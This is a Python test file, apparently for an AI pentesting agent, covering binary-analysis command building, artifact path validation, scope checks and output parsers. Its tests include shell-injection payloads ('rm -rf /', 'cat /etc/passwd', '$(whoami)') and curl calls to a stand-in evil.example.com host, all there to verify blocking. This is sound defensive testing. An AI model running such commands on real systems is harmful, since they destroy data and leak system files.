"""
Testes da Fase 12 - analise de binarios/artefatos locais.

Cobre: construcao dos comandos de analise (bin_info/strings/symbols/disasm/
harden), validacao de caminho de artefato (resolve_artifact: existencia +
allowlist via PENTAGENT_ARTIFACTS_DIR + bloqueio de injecao de shell), o
tratamento de escopo para artefatos locais (sem falso positivo de dominio em
nomes como `app.exe`) e os parsers de saida.
"""
from __future__ import annotations

import os

import pytest

from pentagent.safety.scope import Scope
from pentagent.tools.spec import (
    ToolValidationError,
    build_command,
    get_spec,
    parse_bin_checksec,
    parse_bin_disasm,
    parse_bin_info,
    parse_bin_strings,
    resolve_artifact,
)


@pytest.fixture
def artifact(tmp_path):
    f = tmp_path / "sample.bin"
    f.write_bytes(b"ELF\x7f PASSWORD=secret123 http://evil.example.com/x\n")
    return f


# --------------------------------------------------------------------------- #
def test_tool_specs_binarios_registrados():
    for name in ("bin_info", "bin_strings", "bin_symbols", "bin_disasm",
                 "bin_harden", "bin_xrefs", "bin_debug"):
        assert get_spec(name) is not None, name
    # aliases publicos resolvem para as specs corretas
    assert get_spec("file").name == "bin_info"
    assert get_spec("strings").name == "bin_strings"
    assert get_spec("objdump").name == "bin_disasm"


def test_build_bin_info(artifact):
    cmd = build_command("bin_info", {"path": str(artifact)})
    assert cmd.startswith("file -b ")
    assert str(artifact) in cmd


def test_build_bin_strings_com_min_len(artifact):
    cmd = build_command("bin_strings", {"path": str(artifact), "min_len": 8})
    assert cmd == f"strings -n 8 '{artifact}'"


def test_build_bin_disasm_com_secao(artifact):
    cmd = build_command("bin_disasm", {"path": str(artifact), "section": ".text"})
    assert "-j .text" in cmd and "objdump -d -M intel" in cmd


def test_resolve_artifact_arquivo_inexistente():
    with pytest.raises(ToolValidationError):
        resolve_artifact("/caminho/que/nao/existe.bin")


def test_resolve_artifact_bloqueia_injecao(artifact):
    for payload in (f"{artifact}; rm -rf /", f"{artifact} | cat /etc/passwd",
                    f"{artifact}$(whoami)", f"{artifact}`id`"):
        with pytest.raises(ToolValidationError):
            build_command("bin_info", {"path": payload})


def test_resolve_artifact_respeita_raiz_autorizada(artifact, tmp_path, monkeypatch):
    monkeypatch.setenv("PENTAGENT_ARTIFACTS_DIR", str(tmp_path))
    # dentro da raiz: ok
    assert resolve_artifact(str(artifact)) == str(artifact)
    # fora da raiz: bloqueado
    outside = tmp_path.parent / "fora.bin"
    outside.write_bytes(b"x")
    with pytest.raises(ToolValidationError):
        resolve_artifact(str(outside))
    monkeypatch.delenv("PENTAGENT_ARTIFACTS_DIR", raising=False)


# --------------------------------------------------------------------------- #
def test_escopo_artefato_local_sem_falso_positivo(tmp_path):
    """`strings app.exe` nao deve ser tratado como dominio fora do escopo."""
    scope = Scope(["app.exemplo.com"])
    ok, motivo = scope.check_command("file -b 'app.exe'")
    assert ok, motivo
    ok, _ = scope.check_command("objdump -d -M intel 'C:\\\\tools\\\\my_app.exe'")
    assert ok


def test_escopo_artefato_local_bloqueia_url_embutida():
    scope = Scope(["app.exemplo.com"])
    # dentro do escopo: permitido
    ok, _ = scope.check_command("strings 'app.bin'")
    assert ok
    # URL fora do escopo embutida num comando de artefato: bloqueado
    ok, motivo = scope.check_command(
        "gdb -ex 'shell curl http://evil.example.com/x'")
    assert not ok and "evil.example.com" in motivo
    # denylist explicita tem precedencia
    scope2 = Scope(["app.exemplo.com"], ["foradoescopo.com"])
    ok, motivo = scope2.check_command("strings 'x' && curl http://foradoescopo.com")
    # a primeira palavra nao e LOCAL_FILE_TOOL -> extracao completa de hosts
    assert not ok


def test_escopo_normal_ainda_detecta_dominio(tmp_path):
    scope = Scope(["app.exemplo.com"])
    ok, motivo = scope.check_command("nmap -sV outro.exemplo.com")
    assert not ok and "outro.exemplo.com" in motivo


# --------------------------------------------------------------------------- #
def test_parse_bin_strings_destaca_segredos():
    text = "hello\nPASSWORD=secret123\nhttp://evil.example.com/x\nworld"
    out = parse_bin_strings(text)
    assert out["count"] == 4
    assert any("PASSWORD" in s for s in out["interesting"])
    assert any("evil.example.com" in s for s in out["interesting"])


def test_parse_bin_info_primeira_linha():
    out = parse_bin_info("ELF 64-bit LSB executable, x86-64")
    assert out["file_type"].startswith("ELF 64-bit")


def test_parse_bin_disasm_conta_chamadas():
    text = "  400: call system\n  410: nop\n  420: jmp 400"
    out = parse_bin_disasm(text)
    assert len(out["calls"]) == 2
    assert any("system" in s for s in out["suspicious"])


def test_parse_bin_checksec_mitigacoes():
    text = "RELRO: Full RELRO\nCanary: Yes\nNX: No\nPIE: Yes"
    out = parse_bin_checksec(text)
    assert out["mitigations"]["NX"] == "No"
    assert out["hardened_count"] == 3


# --------------------------------------------------------------------------- #
def test_native_bin_hash(artifact):
    from pentagent.tools.base import run_native
    import hashlib
    res = run_native("bin_hash", str(artifact))
    expected = hashlib.sha256(artifact.read_bytes()).hexdigest()
    assert expected in res.output
